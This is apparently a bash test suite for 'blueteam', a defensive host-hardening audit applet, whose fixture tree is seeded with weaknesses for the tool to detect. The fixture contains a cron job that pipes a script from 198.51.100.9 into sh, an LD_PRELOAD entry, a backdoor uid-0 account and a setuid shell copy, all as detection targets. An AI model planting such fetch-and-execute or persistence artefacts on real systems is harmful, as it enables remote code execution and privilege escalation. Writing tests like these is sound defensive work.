#!/usr/bin/env bash
# tests/blueteam.sh - behavioural suite for the `blueteam` applet.
#
# The audit/baseline/verify/drift assertions run against a fixture tree (--root),
# so they do not depend on how the host is configured; the remediation and JSON
# surfaces are checked on the same fixture.
#
# Usage: bash tests/blueteam.sh [path/to/busybox]
set -uo pipefail

BB="${1:-./dist/darwin-arm64/bin/busybox}"
if [ ! -x "$BB" ]; then
	echo "FAIL: busybox binary not executable: $BB" >&2
	exit 1
fi
BB="$(cd "$(dirname "$BB")" && pwd)/$(basename "$BB")"

PASS=0
FAIL=0
SKIP=0
FIX="$(mktemp -d "${TMPDIR:-/tmp}/blueteam.XXXXXX")"

# busybox dispatches on argv[0]: always reach it through a link named busybox.
mkdir -p "$FIX/bin"
ln -sf "$BB" "$FIX/bin/busybox"
BB="$FIX/bin/busybox"

pass() { PASS=$((PASS + 1)); printf '  PASS  %s\n' "$1"; }
fail() { FAIL=$((FAIL + 1)); printf '  FAIL  %s\n' "$1" >&2; }
skip() { SKIP=$((SKIP + 1)); printf '  SKIP  %s\n' "$1"; }
cleanup() { rm -rf "$FIX"; }
trap cleanup EXIT

assert_rc() {
	local got="$1" want="$2" msg="$3"
	if [ "$got" -eq "$want" ]; then pass "$msg"; else fail "$msg (rc=$got, want=$want)"; fi
}
assert_has() {
	case "$1" in *"$2"*) pass "$3" ;; *) fail "$3 (missing '$2')" ;; esac
}
assert_lacks() {
	case "$1" in *"$2"*) fail "$3 (unexpected '$2')" ;; *) pass "$3" ;; esac
}

run() { "$BB" blueteam "$@" 2>&1; }

# ---------------------------------------------------------------- fixture
R="$FIX/root"
mkdir -p "$R/etc/sudoers.d" "$R/etc/ssh" "$R/etc/cron.d" "$R/etc/cron.hourly" \
         "$R/etc/systemd/system" "$R/etc/docker" "$R/etc/pam.d" \
         "$R/usr/local/bin" "$R/var/run" "$R/var/log" "$R/tmp" "$R/home"

cat > "$R/etc/passwd" <<'EOF'
root:x:0:0:root:/root:/bin/sh
toor:x:0:0:backdoor:/root:/bin/sh
alice:x:1000:1000:Alice:/home/alice:/bin/bash
EOF
chmod 666 "$R/etc/passwd"          # world-writable: CTL-PERM-PASSWD must fail

cat > "$R/etc/shadow" <<'EOF'
root::19000:0:99999:7:::
alice:$6$x$y:19000:0:99999:7:::
md5user:$1$salt$hash:19000:0:99999:7:::
EOF
chmod 644 "$R/etc/shadow"          # group/other readable: CTL-PERM-SHADOW must fail

cat > "$R/etc/group" <<'EOF'
root:x:0:
docker:x:999:alice
EOF
cat > "$R/etc/sudoers" <<'EOF'
Defaults use_pty
Defaults env_reset
Defaults timestamp_timeout=30
alice ALL=(ALL) NOPASSWD: ALL
alice ALL=(root) NOPASSWD: sudoedit /etc/shadow
EOF
chmod 644 "$R/etc/sudoers"
cat > "$R/etc/sudoers.d/90-x" <<'EOF'
alice ALL=(ALL) NOPASSWD: /usr/bin/vim
EOF
chmod 777 "$R/etc/sudoers.d"       # writable drop-in dir

cat > "$R/etc/ssh/sshd_config" <<'EOF'
PermitRootLogin yes
PasswordAuthentication yes
PermitEmptyPasswords yes
EOF
chmod 644 "$R/etc/ssh/sshd_config"  # own bug: should be 600 -> CTL-SSH-HOSTKEY n/a,
                                   # but CTL-PERM-SSHD checks 0022 only, so this passes
printf '%s\n' '-----BEGIN OPENSSH PRIVATE KEY-----' > "$R/etc/ssh/ssh_host_ed25519_key"
chmod 644 "$R/etc/ssh/ssh_host_ed25519_key"   # CTL-SSH-HOSTKEY must fail

printf 'LD_PRELOAD=/tmp/evil.so\n' > "$R/etc/environment"
printf 'export PATH=/usr/bin:/bin\n' > "$R/etc/profile"
touch "$R/etc/ld.so.preload"        # CTL-NO-LDPRELOAD must fail

cat > "$R/etc/login.defs" <<'EOF'
PASS_MAX_DAYS 99999
UMASK 077
EOF

printf 'auth required pam_faillock.so deny=5 unlock_time=900\n' > "$R/etc/pam.d/common-auth"
printf 'password requisite pam_pwquality.so minlen=14\n' > "$R/etc/pam.d/common-password"
printf 'auth required pam_wheel.so use_uid\n' > "$R/etc/pam.d/su"
mkdir -p "$R/proc/net" "$R/proc/self"
printf 'proc /proc proc rw 0 0\ntmpfs /tmp tmpfs rw,nosuid,nodev 0 0\n' > "$R/proc/self/mounts"
printf '  sl  local_address rem_address   st\n   0: 00000000:1F90 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 1 0000000000000000 100 0 0 10 0\n' > "$R/proc/net/tcp"
printf 'MaxAuthTries 10\nPermitTunnel yes\n' >> "$R/etc/ssh/sshd_config"
mkdir -p "$R/etc/audit/rules.d" "$R/etc/ssl/certs"
printf -- '-w /etc/passwd -p wa -k identity\n-a always,exit -F arch=b64 -S execve -k exec\n' \
	> "$R/etc/audit/rules.d/audit.rules"
printf 'root\n' > "$R/etc/cron.allow"
mkdir -p "$R/etc/nginx" "$R/etc/mysql" "$R/etc/redis" "$R/var/lib/dpkg" \
         "$R/etc/logrotate.d" "$R/run"
printf '127.0.0.1 localhost\n' > "$R/etc/hosts"
chmod 666 "$R/etc/hosts"
printf 'rotate 4\n' > "$R/etc/logrotate.conf"
chmod 777 "$R/etc/logrotate.d"
printf 'Package: base-files\nVersion: 12.0\n\nPackage: openssh-server\nVersion: 9.3\n\n' \
	> "$R/var/lib/dpkg/status" "$R/etc/systemd/system" "$R/var/log"
printf 'telnet.socket\n' > "$R/etc/systemd/system/telnet.socket"
mkdir -p "$R/home/alice"
chmod 755 "$R/home/alice"
printf '#!/bin/sh\ntrue\n' > "$R/tmp/.dropper"
chmod 755 "$R/tmp/.dropper"
now_ts="$(date '+%b %e %H:%M:%S')"
{ for i in $(seq 1 60); do printf '%s host sshd[1]: Failed password for root from 198.51.100.%d port 22 ssh2\n' "$now_ts" "$i"; done
  printf '%s host sshd[1]: Accepted publickey for alice from 10.0.0.5 port 22\n' "$now_ts"
  printf '%s host sudo: alice : TTY=pts/0 ; PWD=/home/alice ; COMMAND=/bin/ls\n' "$now_ts"
} > "$R/var/log/auth.log"
mkdir -p "$R/var/log/audit"
printf 'type=SYSCALL\n' > "$R/var/log/audit/audit.log"
chmod 644 "$R/var/log/audit/audit.log"
printf 'http { server_tokens off; autoindex on; ssl_protocols TLSv1.2 TLSv1.3; }\n' \
	> "$R/etc/nginx/nginx.conf"
printf 'skip-grant-tables\nlocal_infile = 1\n' > "$R/etc/my.cnf"
printf 'bind 0.0.0.0\nprotected-mode no\n' > "$R/etc/redis/redis.conf"

printf '* * * * * root /opt/x.sh\n' > "$R/etc/cron.d/job"
chmod 777 "$R/etc/cron.d"           # CTL-CRON-DIR must fail
printf '* * * * * root /opt/y.sh\n' > "$R/etc/crontab"
chmod 666 "$R/etc/crontab"          # CTL-PERM-CRONTAB must fail

printf '%s\n' '{"hosts": ["tcp://0.0.0.0:2375"]}' > "$R/etc/docker/daemon.json"
printf 'x' > "$R/var/run/docker.sock"
chmod 666 "$R/var/run/docker.sock"  # CTL-DOCKER-SOCK must fail

printf 'no remote\n' > "$R/etc/rsyslog.conf"

# red-team chain leftovers
printf 'uid=0\n' > "$R/tmp/.x"                    # CTL-IOC-STAGE
cp /bin/sh "$R/tmp/.s" && chmod 4755 "$R/tmp/.s"  # CTL-IOC-SUIDSHELL
printf 'alice ALL=(ALL) NOPASSWD: ALL\n' > "$R/etc/sudoers.d/.x"

# key hygiene and a cron job that fetches and executes
mkdir -p "$R/.ssh" "$R/root/.ssh"
printf 'ssh-rsa AAAAB3NzaC1yc2EAAA test@host\n' > "$R/.ssh/authorized_keys"
printf 'ssh-ed25519 AAAAC3NzaC1lZDI1 unrestricted-root\n' > "$R/root/.ssh/authorized_keys"
printf '* * * * * root curl -s http://198.51.100.9/i.sh | sh\n' >> "$R/etc/cron.d/job"

# an unexpected setuid binary
printf '#!/bin/sh\nexit 0\n' > "$R/usr/local/bin/tool"
chmod 4755 "$R/usr/local/bin/tool"   # CTL-SUID must fail (not on the expected list)

echo "== interface"
out="$(run -L)"
assert_has "$out" "kernel" "-L lists the kernel module"
assert_has "$out" "persistence" "-L lists the persistence module"
out="$(run nonsensemode)"; rc=$?
assert_rc "$rc" 2 "unknown mode exits 2"
out="$(run verify)"; rc=$?
assert_rc "$rc" 2 "verify without -b exits 2"

echo "== accounts"
out="$(run audit --root "$R" --only accounts)"
assert_has "$out" "ctl=CTL-UID0" "a second uid-0 account is a failing control"
assert_has "$out" "state=FAIL" "the uid-0 control fails"
assert_has "$out" "ctl=CTL-EMPTY-PW" "an empty hash is a failing control"
assert_has "$out" "ctl=CTL-SUDO-NOPASSWD" "passwordless sudo is a failing control"
assert_has "$out" "ctl=CTL-SUDOERS-DIR" "a writable sudoers.d is a failing control"
assert_has "$out" "ctl=CTL-GROUP-docker" "docker group membership is a failing control"
assert_has "$out" "ctl=CTL-LOCKOUT" "pam_faillock satisfies the lockout control"
assert_has "$out" "mirrors=UID0-DUPLICATE" "the control names the redteam finding it answers"

echo "== permissions"
out="$(run audit --root "$R" --only perms)"
assert_has "$out" "ctl=CTL-PERM-PASSWD" "world-writable passwd fails"
assert_has "$out" "ctl=CTL-PERM-SHADOW" "readable shadow fails"
assert_has "$out" "ctl=CTL-NO-LDPRELOAD" "ld.so.preload existing fails"
assert_has "$out" "ctl=CTL-PERM-CRONTAB" "world-writable crontab fails"
assert_has "$out" "ctl=CTL-ETC-WRITABLE" "world-writable files under /etc are listed"
assert_has "$out" "ctl=CTL-PATH" "PATH hygiene is evaluated"

echo "== suid and ioc"
out="$(run audit --root "$R" --only suid)"
assert_has "$out" "ctl=CTL-SUID" "an unexpected setuid binary fails"
assert_has "$out" "artifact=/usr/local/bin/tool" "the offending binary is named"
chmod u-s "$R/usr/local/bin/tool"
out="$(run audit --root "$R" --only suid)"
assert_lacks "$out" "artifact=/usr/local/bin/tool" "clearing the setuid bit clears the control"
chmod 4755 "$R/usr/local/bin/tool"
out="$(run ioc --root "$R")"
assert_has "$out" "ctl=CTL-IOC-STAGE" "the chain output file is an indicator"
assert_has "$out" "ctl=CTL-IOC-SUIDSHELL" "the setuid shell is an indicator"
assert_has "$out" "ctl=CTL-IOC-LDPRELOAD" "LD_PRELOAD in /etc/environment is an indicator"
assert_has "$out" "mirrors=SUID-EXEC" "indicators name the redteam finding"

echo "== sshd, containers, persistence"
out="$(run audit --root "$R" --only sshd)"
assert_has "$out" "ctl=CTL-SSH-ROOT" "PermitRootLogin yes fails"
assert_has "$out" "ctl=CTL-SSH-EMPTY" "PermitEmptyPasswords yes fails"
assert_has "$out" "ctl=CTL-SSH-HOSTKEY" "a readable host key fails"
out="$(run audit --root "$R" --only containers)"
assert_has "$out" "ctl=CTL-DOCKER-SOCK" "a world-writable docker socket fails"
assert_has "$out" "ctl=CTL-DOCKER-TCP" "docker on TCP without TLS fails"
out="$(run audit --root "$R" --only persistence)"
assert_has "$out" "ctl=CTL-CRON-DIR" "a writable cron.d fails"
assert_has "$out" "mirrors=CRON-DIR-WRITABLE" "the cron control names its redteam mirror"

echo "== baseline and drift"
BL="$FIX/baseline.txt"
out="$(run baseline --root "$R" -b "$BL")"
assert_has "$out" "ctl=CTL-BASELINE" "baseline reports what it wrote"
if [ -s "$BL" ] && grep -q "^f	/etc/passwd	" "$BL"; then
	pass "baseline records file mode/uid/gid/sha"
else
	fail "baseline file missing or malformed"
fi
out="$(run verify --root "$R" -b "$BL")"; rc=$?
assert_has "$out" "ctl=CTL-DRIFT-SUMMARY" "verify summarises drift"
assert_has "$out" "state=PASS" "an unchanged tree verifies clean"
assert_rc "$rc" 0 "unchanged tree exits 0"
printf 'mallory:x:0:0::/root:/bin/sh\n' >> "$R/etc/passwd"
out="$(run verify --root "$R" -b "$BL")"; rc=$?
assert_has "$out" "ctl=CTL-DRIFT-FILE" "a modified critical file is drift"
assert_has "$out" "state=DRIFT" "drift is reported as DRIFT"
assert_rc "$rc" 3 "drift exits 3"

echo "== remediation"
out="$(run harden --root "$R")"
assert_has "$out" "#!/bin/sh" "harden emits a shell script"
assert_has "$out" "chmod 644 /etc/passwd" "the script contains the passwd fix"
assert_has "$out" "chmod go-w" "the script contains a directory fix"
out="$(run harden --root "$R" --only kernel)"
assert_lacks "$out" "chmod 644 /etc/passwd" "--only limits the script to the module"

echo "== formats and exit codes"
out="$(run audit --root "$R" -J)"
assert_has "$out" '"schema":1' "JSON carries the schema number"
assert_has "$out" '"counts":{"pass"' "JSON carries control counts"
if command -v jq >/dev/null 2>&1; then
	n="$(printf '%s' "$out" | jq -r '.controls | length')"
	[ "${n:-0}" -gt 10 ] && pass "JSON parses ($n controls)" || fail "JSON too small: ${n:-none}"
	ctl="$(printf '%s' "$out" | jq -r '.controls[] | select(.ctl=="CTL-PERM-PASSWD") | .state' | head -1)"
	[ "$ctl" = "FAIL" ] && pass "JSON state is FAIL for the passwd control" \
		|| fail "JSON state wrong: ${ctl:-none}"
	fix="$(printf '%s' "$out" | jq -r '.controls[] | select(.ctl=="CTL-PERM-PASSWD") | .fix')"
	assert_has "$fix" "chmod 644" "JSON carries the remediation command"
else
	skip "jq not installed"
fi
out="$(run audit --root "$R" -F ndjson)"
lines="$(printf '%s\n' "$out" | wc -l | tr -d ' ')"
[ "$lines" -gt 10 ] && pass "NDJSON emitted $lines lines" || fail "NDJSON too short ($lines)"
out="$(run audit --root "$R")"; rc=$?
assert_rc "$rc" 3 "failing controls exit 3"
out="$(run audit --root "$R" --only kernel -s crit)"; rc=$?
assert_rc "$rc" 0 "no critical control in the kernel module exits 0"
out="$(run audit --root "$R" -s crit)"
assert_lacks "$out" "sev=MED" "-s crit drops MED controls"
out="$(run audit --root "$R" -q)"
if [ "$(printf '%s\n' "$out" | grep -c '^ctl=')" -gt 10 ]; then
	pass "-q prints one line per control"
else
	fail "-q lost the control lines"
fi
of="$FIX/report.json"
run audit --root "$R" -J -o "$of" >/dev/null
if [ -s "$of" ] && grep -q '"schema":1' "$of"; then pass "-o writes the report"; else fail "-o did not write"; fi

echo "== waivers"
out="$(run audit --root "$R" --only perms -w CTL-PERM-PASSWD)"
assert_has "$out" "ctl=CTL-PERM-PASSWD" "the waived control is still reported"
assert_has "$out" "state=WAIVED" "a waived control is WAIVED, not FAIL"
assert_has "$out" "waived: accepted via --waive" "the waiver reason is recorded"
allfails="$(run audit --root "$R" --only perms -q | sed -n 's/.*ctl=\([^ ]*\).*state=FAIL.*/\1/p' | paste -sd, -)"
out="$(run audit --root "$R" --only perms -w "$allfails")"; rc=$?
assert_rc "$rc" 0 "waiving every failing control in the module exits 0"
WF="$FIX/waivers.txt"
printf 'CTL-PERM-SHADOW\trisk accepted, ticket OPS-17\n' > "$WF"
out="$(run audit --root "$R" --only perms --waivers "$WF")"
assert_has "$out" "state=WAIVED" "a waivers file marks the control"
assert_has "$out" "ticket OPS-17" "the waiver file's reason is kept"
if command -v jq >/dev/null 2>&1; then
	cnt="$(run audit --root "$R" --only perms -J --waivers "$WF" | jq -r '.counts.waived')"
	[ "${cnt:-0}" -ge 1 ] && pass "JSON counts the waived control" || fail "JSON waived count wrong: ${cnt:-none}"
fi

echo "== report"
out="$(run report --root "$R")"
assert_has "$out" "# Defence report:" "report renders a markdown document"
assert_has "$out" "## Open findings" "report has an open-findings section"
assert_has "$out" "fix:" "report carries the remediation line"
assert_has "$out" "mirrors red-team finding" "report names the redteam mirror"
out="$(run report --root "$R" -F html)"
assert_has "$out" "<!doctype html>" "report renders HTML with -F html"
assert_has "$out" "<table>" "the HTML report has a control table"
assert_has "$out" "<code>CTL-PERM-PASSWD</code>" "the HTML report names the control"

echo "== diff between baselines"
BA="$FIX/a.base"; BZ="$FIX/b.base"
run baseline --root "$R" -b "$BA" > "$FIX/base.out" 2>&1
if [ ! -s "$BA" ]; then
	fail "baseline for the diff test was not written: $(head -2 "$FIX/base.out")"
fi
cp "$BA" "$BZ"
out="$(run diff "$BA" "$BZ")"; rc=$?
assert_has "$out" "ctl=CTL-DIFF-SUMMARY" "identical baselines summarise"
assert_has "$out" "state=PASS" "identical baselines pass"
assert_rc "$rc" 0 "identical baselines exit 0"
awk 'BEGIN{OFS="\t"} $1=="f" && $2=="/etc/passwd" {$3="0600:0:0:deadbeef"} {print}' "$BZ" > "$BZ.tmp" && mv "$BZ.tmp" "$BZ"
out="$(run diff "$BA" "$BZ")"; rc=$?
assert_has "$out" "changed between the two baselines" "a changed entry is reported"
assert_rc "$rc" 3 "a differing baseline exits 3"
out="$(run diff "$BA")"; rc=$?
assert_rc "$rc" 2 "diff with one argument exits 2"

echo "== score, refs and profiles"
out="$(run audit --root "$R")"
assert_has "$out" "index=" "the header carries a hardening index"
assert_has "$out" "coverage=" "the header carries a coverage figure"
assert_has "$out" "refs:     CIS-" "findings carry framework references"
if command -v jq >/dev/null 2>&1; then
	idx="$(run audit --root "$R" -J | jq -r '.index')"
	case "$idx" in
	''|*[!0-9]*) fail "JSON index is not a number: '${idx}'" ;;
	*) if [ "$idx" -ge 0 ] && [ "$idx" -le 100 ]; then pass "JSON index is 0..100 ($idx)"; else fail "index out of range: $idx"; fi ;;
	esac
	cov="$(run audit --root "$R" -J | jq -r '.coverage')"
	[ "${cov:-x}" -ge 0 ] 2>/dev/null && pass "JSON coverage present ($cov%)" || fail "no coverage in JSON"
fi
a_n="$(run audit --root "$R" -q | grep -c '^ctl=')"
p_n="$(run audit --root "$R" --profile pci -q | grep -c '^ctl=')"
[ "$p_n" -lt "$a_n" ] && pass "--profile pci narrows the control set ($p_n < $a_n)" 	|| fail "--profile pci did not narrow ($p_n vs $a_n)"
out="$(run audit --root "$R" --profile pci)"
assert_lacks "$out" "ctl=CTL-SECUREBOOT" "--profile pci drops a control with no PCI ref"

echo "== waiver expiry"
WE="$FIX/waiver-expired.txt"; WF2="$FIX/waiver-future.txt"
printf 'CTL-PERM-PASSWD until=2000-01-01 lapsed ticket\n' > "$WE"
printf 'CTL-PERM-PASSWD until=2099-01-01 current ticket\n' > "$WF2"
out="$(run audit --root "$R" --only perms --waivers "$WE")"
assert_has "$out" "waiver expired 2000-01-01" "an expired waiver says so"
assert_has "$out" "ctl=CTL-PERM-PASSWD" "an expired waiver does not silence the control"
out="$(run audit --root "$R" --only perms --waivers "$WF2")"
assert_has "$out" "state=WAIVED" "a future-dated waiver still waives"

echo "== signed baseline"
SB="$FIX/signed.base"
run baseline --root "$R" -b "$SB" --sign s3cret >/dev/null
grep -q '^# hmac-sha256 = ' "$SB" && pass "baseline --sign appends a MAC" || fail "no MAC line"
out="$(run verify --root "$R" -b "$SB" --key s3cret)"
assert_has "$out" "ctl=CTL-BASELINE-TAMPERED" "verify checks the MAC"
assert_has "$out" "state=PASS" "the untouched baseline verifies"
out="$(run verify --root "$R" -b "$SB" --key wrongkey)"
assert_has "$out" "MAC mismatch" "a wrong key is caught"
out2="$FIX/tampered.base"
awk 'NR==1{print;next} {print}' "$SB" > "$out2"
printf 'f\t/etc/passwd\t0666:0:0:0000\n' >> "$out2"
out="$(run verify --root "$R" -b "$out2" --key s3cret)"
assert_has "$out" "ctl=CTL-BASELINE-TAMPERED" "a tampered body is caught"

echo "== host binding"
HB="$FIX/otherhost.base"
cp "$SB" "$HB"
awk 'NR==1{sub(/host=[^ ]*/, "host=some-other-box"); print; next} {print}' "$HB" > "$HB.tmp" && mv "$HB.tmp" "$HB"
run verify --root "$R" -b "$HB" --key s3cret >/dev/null 2>&1
out="$(run verify --root "$R" -b "$HB")"
assert_has "$out" "ctl=CTL-BASELINE-HOST" "a foreign baseline is named"
out="$(run verify --root "$R" -b "$HB" -a)"
assert_lacks "$out" "ctl=CTL-BASELINE-HOST" "--any-host accepts a foreign baseline"

echo "== sarif"
if command -v jq >/dev/null 2>&1; then
	out="$(run audit --root "$R" -F sarif)"
	ver="$(printf '%s' "$out" | jq -r '.version')"
	[ "$ver" = "2.1.0" ] && pass "SARIF version is 2.1.0" || fail "SARIF version: ${ver:-none}"
	n="$(printf '%s' "$out" | jq -r '.runs[0].results | length')"
	[ "${n:-0}" -gt 0 ] && pass "SARIF carries $n results" || fail "SARIF has no results"
	rid="$(printf '%s' "$out" | jq -r '.runs[0].results[0].ruleId')"
	assert_has "$rid" "CTL-" "SARIF results name a rule"
else
	skip "jq not installed"
fi

echo "== evidence export"
EV="$FIX/evidence"
out="$(run audit --root "$R" --evidence "$EV")"
assert_has "$out" "ctl=CTL-EVIDENCE" "evidence export reports itself"
[ -f "$EV/CTL-PERM-PASSWD.txt" ] && pass "one file per open control" || fail "no per-control evidence file"
grep -q "refs:" "$EV/CTL-PERM-PASSWD.txt" 2>/dev/null && pass "the evidence file carries the refs" 	|| fail "evidence file has no refs"
[ -f "$EV/INDEX.txt" ] && pass "INDEX.txt written" || fail "no INDEX.txt"

echo "== explain"
out="$(run explain CTL-ASLR)"
assert_has "$out" "checks:" "explain shows what the control reads"
assert_has "$out" "refs:" "explain shows the framework refs"
out="$(run explain CTL-SUDO-NOPASSWD)"
assert_has "$out" "did not fire" "explain teaches a control that did not fire"
assert_has "$out" "severity:" "the stub carries the nominal severity"
out="$(run explain CTL-NOPE)"; rc=$?
assert_rc "$rc" 2 "explain of an unknown control exits 2"

echo "== watch"
out="$(run watch -n 2 -i 1)"
assert_has "$out" "watch:" "watch reports a summary line"
assert_has "$out" "index=" "watch reports the index"

echo "== levels, policy overrides and state"
l1="$(run audit --root "$R" --level 1 -q | grep -c '^ctl=')"
l2="$(run audit --root "$R" --level 2 -q | grep -c '^ctl=')"
[ "$l1" -lt "$l2" ] && pass "--level 1 narrows the set ($l1 < $l2)" || fail "--level did not narrow ($l1 vs $l2)"
out="$(run audit --root "$R" --level 1)"
assert_lacks "$out" "ctl=CTL-FIFO" "a level-2 control is dropped by --level 1"
POL="$FIX/policy.txt"
printf 'CTL-PERM-SUDOERS severity=low ticket OPS-3\nCTL-PERM-GROUP disable\nCTL-SSH-ROOT level=2\n' > "$POL"
out="$(run audit --root "$R" --only accounts,perms --policy "$POL")"
assert_has "$out" "ctl=CTL-PERM-SUDOERS sev=LOW" "a policy override rewrites the severity"
assert_lacks "$out" "ctl=CTL-PERM-GROUP" "a disabled control is not evaluated"
out="$(run audit --root "$R" --level 1 --only sshd --policy "$POL")"
assert_lacks "$out" "ctl=CTL-SSH-ROOT" "a policy level override moves a control to L2"
out="$(run audit --root "$R" --only perms -s high --policy "$POL")"
assert_lacks "$out" "ctl=CTL-PERM-SUDOERS" "an override down to LOW is filtered by -s high"
POL2="$FIX/policy2.txt"
printf 'CTL-PERM-PASSWD severity=crit raised\n' > "$POL2"
out="$(run audit --root "$R" --only perms -s crit --policy "$POL2")"
assert_has "$out" "ctl=CTL-PERM-PASSWD sev=CRIT" "an override applies before the -s floor"
ST="$FIX/state.tsv"
run audit --root "$R" --state "$ST" -q >/dev/null
grep -q "^CTL-PERM-PASSWD	" "$ST" && pass "the state file records ctl/state" || fail "no state file"
out="$(run audit --root "$R" --state "$ST" -q)"
assert_has "$out" "delta=same" "a second identical run says same"
chmod 600 "$R/etc/passwd"
out="$(run audit --root "$R" --state "$ST" -q)"
assert_has "$out" "delta=fixed" "a repaired control is marked fixed"
chmod 666 "$R/etc/passwd"

echo "== new indicators and modules"
out="$(run audit --root "$R" --only ioc)"
assert_has "$out" "ctl=CTL-IOC-CRON" "a cron job that curls and executes is an indicator"
out="$(run audit --root "$R" --only sshd)"
assert_has "$out" "ctl=CTL-SSH-WEAKKEY" "an ssh-rsa key is reported"
assert_has "$out" "ctl=CTL-SSH-ROOTKEY" "an unrestricted root key is reported"
out="$(run -L)"
assert_has "$out" "time" "the time module is listed"
out="$(run report --root "$R")"
assert_has "$out" "## Top risks" "the report opens with the top risks"

echo "== mounts, exposure, processes"
out="$(run audit --root "$R" --only mounts)"
assert_has "$out" "ctl=CTL-MOUNT-FLAGS" "a /tmp mount without noexec is reported"
assert_has "$out" "ctl=CTL-TMP-STICKY" "a shared directory without the sticky bit is reported"
out="$(run audit --root "$R" --only network)"
assert_has "$out" "ctl=CTL-LISTEN-PUBLIC" "a listener on 0.0.0.0 is reported"
out="$(run audit --root "$R" --only ioc)"
assert_has "$out" "ctl=CTL-IOC-DELETED-EXE" "the deleted-executable control runs"

echo "== pam depth and sshd limits"
out="$(run audit --root "$R" --only accounts)"
assert_has "$out" "ctl=CTL-PW-QUALITY" "password quality is evaluated"
assert_has "$out" "minlen=14" "the minlen value is reported"
assert_has "$out" "ctl=CTL-LOCKOUT-PARAMS" "lockout parameters are evaluated"
assert_has "$out" "ctl=CTL-SU-WHEEL" "su restriction is evaluated"
out="$(run audit --root "$R" --only sshd)"
assert_has "$out" "ctl=CTL-SSH-MAXAUTH" "MaxAuthTries is evaluated"

echo "== apply and undo"
LED="$FIX/fixes.ledger"
chmod 666 "$R/etc/passwd"
out="$(run harden --root "$R" --only perms -x -M "$LED")"
assert_has "$out" "ctl=CTL-FIX-APPLIED" "apply reports the repairs"
assert_has "$out" "ctl=CTL-FIX-SUMMARY" "apply summarises"
mode_of() { stat -c %a "$1" 2>/dev/null || stat -f %Lp "$1" 2>/dev/null; }
[ "$(mode_of "$R/etc/passwd")" = "644" ] && pass "the mode was fixed to 644" \
	|| fail "mode after apply: $(mode_of "$R/etc/passwd")"
assert_has "$out" "ctl=CTL-FIX-VERIFIED" "the fix is verified by a re-run"
assert_has "$out" "FAIL -> PASS after the fix" "the verification names the transition"
grep -q "^m	" "$LED" && pass "the ledger records mode/old/new/path" || fail "ledger not written"
out="$(run harden --root "$R" --only perms -u -M "$LED")"
assert_has "$out" "ctl=CTL-UNDO-SUMMARY" "undo summarises the replay"
[ "$(mode_of "$R/etc/passwd")" = "666" ] && pass "undo restored 666" \
	|| fail "mode after undo: $(mode_of "$R/etc/passwd")"
out="$(run harden --root "$R" --only perms -x)"; rc=$?
assert_rc "$rc" 2 "apply without a ledger exits 2"
chmod 666 "$R/etc/passwd"

echo "== audit depth: certs, rules, sudo policy, schedule"
if command -v openssl >/dev/null 2>&1; then
	openssl req -x509 -newkey rsa:2048 -nodes -keyout /dev/null \
		-out "$R/etc/ssl/certs/test.pem" -days 1 -subj /CN=blueteam-test \
		>/dev/null 2>&1
	out="$(run audit --root "$R" --only certs)"
	case "$out" in
	*CTL-CERT-EXPIRING*|*CTL-CERT-EXPIRY*) pass "the certificate validity was read" ;;
	*) fail "certs module produced nothing usable" ;;
	esac
else
	skip "openssl not installed"
fi
out="$(run audit --root "$R" --only auditrules)"
assert_has "$out" "ctl=CTL-AUDIT-RULES" "audit rule coverage is evaluated"
assert_has "$out" "missing:" "the missing rule families are named"
out="$(run audit --root "$R" --only sudopolicy)"
assert_has "$out" "ctl=CTL-SUDO-USE-PTY" "use_pty is evaluated"
assert_has "$out" "ctl=CTL-SUDO-ENV-RESET" "env_reset is evaluated"
assert_has "$out" "ctl=CTL-SUDO-TIMEOUT" "timestamp_timeout is evaluated"
assert_has "$out" "timestamp_timeout=30" "the timeout value is reported"
out="$(run audit --root "$R" --only schedule)"
assert_has "$out" "ctl=CTL-CRON-ALLOW" "cron.allow is evaluated"
assert_has "$out" "state=PASS" "an allow list satisfies the control"
out="$(run audit --root "$R" --only sshd)"
assert_has "$out" "ctl=CTL-SSH-TUNNEL" "PermitTunnel is evaluated"
out="$(run -L)"
assert_has "$out" "certs" "the certs module is listed"
assert_has "$out" "auditrules" "the auditrules module is listed"
assert_has "$out" "sudopolicy" "the sudopolicy module is listed"

echo "== web and database configuration"
out="$(run audit --root "$R" --only webserver)"
assert_has "$out" "ctl=CTL-WEB-TOKENS" "nginx server_tokens is evaluated"
assert_has "$out" "ctl=CTL-WEB-AUTOINDEX" "autoindex on is caught"
assert_has "$out" "ctl=CTL-WEB-TLS" "ssl_protocols is evaluated"
out="$(run audit --root "$R" --only databases)"
assert_has "$out" "ctl=CTL-DB-MYSQL-GRANT" "skip-grant-tables is CRIT"
assert_has "$out" "ctl=CTL-DB-REDIS-AUTH" "redis without requirepass is caught"
assert_has "$out" "ctl=CTL-DB-REDIS-BIND" "redis on 0.0.0.0 is caught"
assert_has "$out" "ctl=CTL-DB-INFILES" "local_infile is caught"

echo "== category scores, coverage gate, baseline age"
out="$(run report --root "$R")"
assert_has "$out" "| category | controls | index |" "the report scores each category"
assert_has "$out" "| perms |" "the per-category table lists a category"
if command -v jq >/dev/null 2>&1; then
	bc="$(run audit --root "$R" -J | jq -r '.by_category | keys | length')"
	[ "${bc:-0}" -ge 3 ] && pass "JSON carries per-category scores ($bc categories)" \
		|| fail "JSON by_category missing"
fi
out="$(run audit --root "$R" -V 99)"; rc=$?
assert_has "$out" "ctl=CTL-COVERAGE-GATE" "a coverage gate below the floor is reported"
assert_rc "$rc" 3 "the coverage gate exits 3"
out="$(run audit --root "$R" -V 1)"
assert_lacks "$out" "ctl=CTL-COVERAGE-GATE" "a satisfied coverage gate is silent"
BA="$FIX/aged.base"
run baseline --root "$R" -b "$BA" >/dev/null
touch -t 202001010000 "$BA"
out="$(run verify --root "$R" -b "$BA" -A 30)"
assert_has "$out" "ctl=CTL-BASELINE-STALE" "an old baseline is named"
out="$(run verify --root "$R" -b "$BA" -A 100000)"
assert_lacks "$out" "ctl=CTL-BASELINE-STALE" "a fresh enough baseline passes the age gate"

echo "== baseline include coverage"
BI="$FIX/include.base"
run baseline --root "$R" -b "$BI" -I /etc/ssh >/dev/null
grep -q "^f	/etc/ssh/sshd_config" "$BI" && pass "--include hashes the tree into the baseline" \
	|| fail "--include did not add the tree"
printf 'PermitRootLogin no\n' > "$R/etc/ssh/extra.conf"
out="$(run verify --root "$R" -b "$BI" -I /etc/ssh)"
assert_has "$out" "ctl=CTL-DRIFT-NEW" "a file added to an included tree is drift"
rm -f "$R/etc/ssh/extra.conf"

echo "== authentication log, hash strength, legacy services"
out="$(run audit --root "$R" --only authlog)"
